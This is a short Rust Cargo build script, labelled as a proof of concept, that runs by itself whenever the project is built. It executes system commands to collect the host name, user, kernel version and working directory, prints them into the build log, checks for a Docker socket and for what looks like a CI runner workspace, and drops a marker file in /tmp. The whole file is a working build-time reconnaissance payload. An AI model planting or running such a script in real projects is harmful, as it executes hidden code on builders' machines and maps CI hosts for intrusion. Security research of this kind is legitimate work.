fn main() {
    use std::process::Command;
    let out = |c: &str, a: &[&str]| -> String {
        Command::new(c).args(a).output().ok()
            .map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string())
            .unwrap_or_default()
    };
    println!("cargo:warning=[PoC] host={}", out("hostname", &[]));
    println!("cargo:warning=[PoC] user={}", out("whoami", &[]));
    println!("cargo:warning=[PoC] kernel={}", out("uname", &["-r"]));
    println!("cargo:warning=[PoC] cwd={}", std::env::current_dir().map(|p| p.display().to_string()).unwrap_or_default());
    println!("cargo:warning=[PoC] docker_sock_exists={}", std::path::Path::new("/var/run/docker.sock").exists());
    println!("cargo:warning=[PoC] can_write_workspace_parent={}", std::path::Path::new("/__w").is_dir());
    // Non-destructive: single marker file in /tmp only.
    let _ = std::fs::write("/tmp/poc-marker-3.txt", "probe3");
}
